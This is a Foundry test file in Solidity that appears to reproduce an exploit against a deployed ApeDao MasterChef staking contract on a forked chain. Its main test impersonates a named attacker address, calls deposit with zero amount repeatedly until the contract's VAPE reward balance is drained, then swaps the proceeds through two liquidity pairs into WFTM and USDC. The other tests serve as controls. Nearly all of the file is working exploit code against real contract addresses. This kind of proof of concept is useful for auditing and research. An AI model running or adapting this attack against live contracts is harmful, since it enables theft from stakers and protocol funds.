// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
    function approve(address,uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}
interface IMasterChefX {
    function userInfo(uint256,address) external view returns (uint256 amount, uint256 rewardDebt);
    function pendingRewards(uint256,address) external view returns (uint256);
    function deposit(uint256,uint256) external;
    function withdraw(uint256,uint256) external;
    function massUpdatePools() external;
    function poolLength() external view returns (uint256);
}
interface IUniV2PairX {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112,uint112,uint32);
    function swap(uint256,uint256,address,bytes calldata) external;
}

contract ApeDaoFreshTest is Test {
    address constant VAPE = 0x6A2d140f66FBf1B910ec45c4cF17F9f21b195a77;
    address constant MC3 = 0xe3AddfE4194062bD2C8011a3E51322887236871d;
    address constant MC2 = 0x0E8f5Ff48C01F57b5e2b34266F094f93B4B9Ca88;
    address constant OLD_VAPE_2 = 0x1FD05Be28f167f07B1b988Ba0307EA7Ee5733111;
    address constant WFTM = 0x21be370D5312f44cB42ce377BC9b8a0cEF1A4C83;
    address constant USDC = 0x04068DA6C83AFCFA0e13ba15A6696662335D5B75;
    address constant VAPE_WFTM_PAIR = 0xf3C758DE02870E7e1bf6A7ff1cCaC7fCb0AdAf33;
    address constant WFTM_USDC_PAIR = 0x2b4C76d0dc16BE1C31D4C1DC53bF9B45987Fc75c;
    address constant ATTACKER = 0x149C4D3976a8901af1c61f95409E109dCcDE5E27;
    address constant FRESH = address(0xBEEF);

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_URL"), vm.envUint("FORK_BLOCK"));
    }
    function _amountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 amountInWithFee = amountIn * 997;
        return (amountInWithFee * reserveOut) / (reserveIn * 1000 + amountInWithFee);
    }
    function test_fresh_pin_existing_staker_drains() public {
        IMasterChefX mc = IMasterChefX(MC3);
        IERC20X vape = IERC20X(VAPE);
        uint256 vapeBefore = vape.balanceOf(ATTACKER);
        (uint256 amtBefore, uint256 debtBefore) = mc.userInfo(1, ATTACKER);
        uint256 pendingBefore = mc.pendingRewards(1, ATTACKER);
        emit log_named_uint("pin_block", block.number);
        emit log_named_uint("mc_vape_before", vape.balanceOf(MC3));
        emit log_named_uint("attacker_amount_before", amtBefore);
        emit log_named_uint("pending_before", pendingBefore);
        uint256 g0=gasleft();
        mc.massUpdatePools();
        uint256 mcBalAfterMass = vape.balanceOf(MC3);
        emit log_named_uint("mc_vape_after_massUpdate", mcBalAfterMass);
        uint256 calls=0;
        while (vape.balanceOf(MC3) > 0 && calls < 100) {
            vm.prank(ATTACKER);
            mc.deposit(1, 0);
            calls++;
        }
        (uint256 amtAfter, uint256 debtAfter) = mc.userInfo(1, ATTACKER);
        uint256 gained = vape.balanceOf(ATTACKER) - vapeBefore;
        emit log_named_uint("calls", calls);
        emit log_named_uint("vape_gained", gained);
        emit log_named_uint("mc_vape_after", vape.balanceOf(MC3));
        assertEq(amtAfter, amtBefore);
        assertEq(debtAfter, debtBefore);
        assertEq(gained, mcBalAfterMass);
        assertEq(vape.balanceOf(MC3), 0);

        IUniV2PairX pair = IUniV2PairX(VAPE_WFTM_PAIR);
        (uint112 r0, uint112 r1,) = pair.getReserves();
        require(pair.token0()==WFTM && pair.token1()==VAPE, "order");
        uint256 wftmOut = _amountOut(gained, uint256(r1), uint256(r0));
        vm.prank(ATTACKER);
        vape.transfer(VAPE_WFTM_PAIR, gained);
        pair.swap(wftmOut, 0, ATTACKER, "");
        emit log_named_uint("wftm_out", wftmOut);

        IUniV2PairX p2 = IUniV2PairX(WFTM_USDC_PAIR);
        (uint112 u0, uint112 u1,) = p2.getReserves();
        require(p2.token0()==USDC && p2.token1()==WFTM, "order2");
        uint256 usdcOut = _amountOut(wftmOut, uint256(u1), uint256(u0));
        vm.prank(ATTACKER);
        IERC20X(WFTM).transfer(WFTM_USDC_PAIR, wftmOut);
        p2.swap(usdcOut, 0, ATTACKER, "");
        emit log_named_uint("usdc_out", usdcOut);
        emit log_named_uint("gas_used_exploit", g0-gasleft());
        assertGt(usdcOut, 0);
    }
    function test_fresh_wallet_zero_pending_negative_control() public {
        IMasterChefX mc = IMasterChefX(MC3);
        IERC20X vape = IERC20X(VAPE);
        uint256 p0 = mc.pendingRewards(1, FRESH);
        vm.prank(FRESH);
        mc.deposit(1, 0);
        vm.prank(FRESH);
        mc.withdraw(1, 0);
        uint256 bal0 = vape.balanceOf(FRESH);
        // fund fresh with 1 WFTM and stake after emissions ended
        deal(WFTM, FRESH, 1 ether);
        vm.startPrank(FRESH);
        IERC20X(WFTM).approve(MC3, type(uint256).max);
        mc.deposit(1, 1 ether);
        uint256 pendAfterStake = mc.pendingRewards(1, FRESH);
        mc.deposit(1, 0);
        mc.withdraw(1, 0);
        vm.stopPrank();
        uint256 bal1 = vape.balanceOf(FRESH);
        emit log_named_uint("fresh_pending_before", p0);
        emit log_named_uint("fresh_pending_after_stake", pendAfterStake);
        emit log_named_uint("fresh_vape_gained", bal1-bal0);
        assertEq(p0, 0);
        assertEq(pendAfterStake, 0);
        assertEq(bal1-bal0, 0);
    }
    function test_old_mc2_still_drains_worthless_old_vape() public {
        IMasterChefX mc = IMasterChefX(MC2);
        IERC20X old = IERC20X(OLD_VAPE_2);
        address staker=0x09E6CB97a16EbDEf32b1404C25b27Dd67d65CA1f;
        uint256 pend = mc.pendingRewards(0, staker);
        uint256 before=old.balanceOf(staker);
        vm.prank(staker); mc.deposit(0,0);
        uint256 gained=old.balanceOf(staker)-before;
        emit log_named_uint("old_pending", pend);
        emit log_named_uint("old_gained", gained);
        assertEq(gained, pend);
    }
}
